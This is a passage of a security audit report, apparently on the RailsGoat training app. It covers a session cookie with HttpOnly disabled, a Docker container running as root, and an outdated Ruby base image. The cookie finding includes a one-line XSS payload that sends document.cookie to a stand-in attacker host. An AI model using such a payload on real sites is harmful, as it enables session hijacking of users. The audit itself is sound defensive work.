- **Explanation**: The session store explicitly disables the `HttpOnly` flag on the `_railsgoat_session` cookie, meaning the cookie is accessible via `document.cookie` in any JavaScript running in the application's origin. If an attacker achieves any XSS in the application (e.g., via an injected script or stored payload), they can trivially exfiltrate the session cookie with a payload like `new Image().src="https://evil.tld/?c="+document.cookie` and hijack the victim's authenticated session. With `HttpOnly` enabled, the cookie would be shielded from client-side scripts, significantly raising the bar for session theft. The fix is to remove `httponly: false` (the default is `true`), and additionally set `secure: true` so the cookie is only transmitted over HTTPS.

## openshift-configs/Dockerfile

### [MEDIUM] Container runs as root (no USER directive)
- **File**: `openshift-configs/Dockerfile:1-10`
- **CWE**: CWE-250 (Execution with Unnecessary Privileges)
- **Evidence**:
```
FROM ruby:2.6.5
RUN apt-get update -qq && apt-get install -y build-essential libpq-dev nodejs
RUN mkdir /myapp
WORKDIR /myapp
...
RUN chgrp -R 0 /myapp \
  && chmod -R g+rwX /myapp
```
- **Explanation**: The Dockerfile never declares a `USER`. While the `chgrp -R 0` / `chmod -R g+rwX` lines are the standard OpenShift pattern for supporting an arbitrary non-root UID, that mitigation only applies when the platform enforces a random UID (i.e., OpenShift with restricted SCCs). On any plain Docker/Kubernetes deployment (where `runAsUser` is not forced), the application runs as `root` inside the container. Any code execution vulnerability (RCE, SSRF leading to local file reads, etc.) then yields root in the container, increasing impact and enabling container escape primitives. Add an explicit `USER` (e.g., a non-root UID) so the image is safe outside OpenShift as well.

### [MEDIUM] Outdated/EOL base image with known vulnerabilities
- **File**: `openshift-configs/Dockerfile:1-2`
- **CWE**: CWE-1104 (Use of Unmaintained Third Party Components)
- **Evidence**:
```
FROM ruby:2.6.5
RUN apt-get update -qq && apt-get install -y build-essential libpq-dev nodejs
```
- **Explanation**: The image pins Ruby 2.6.5, a release from November 2019. Ruby 2.6 reached end-of-life in March 2022 and no longer receives security patches; 2.6.5 specifically is affected by multiple published CVEs in Ruby and bundled libraries (e.g., CVE-2020-10663 JSON unsafe object creation, CVE-2020-8130 RDoc command injection, CVE-2021-41817 date parsing ReDoS, plus later interpreter fixes). Additionally, `apt-get install` is run without `apt-get upgrade`, so the Debian packages (including `nodejs`, which carries frequent CVEs) are at their original, likely-vulnerable versions. An attacker can exploit any of the known, publicly documented vulnerabilities in the runtime or its OS packages. Upgrade to a supported Ruby version and rebuild regularly to pull patched OS packages.
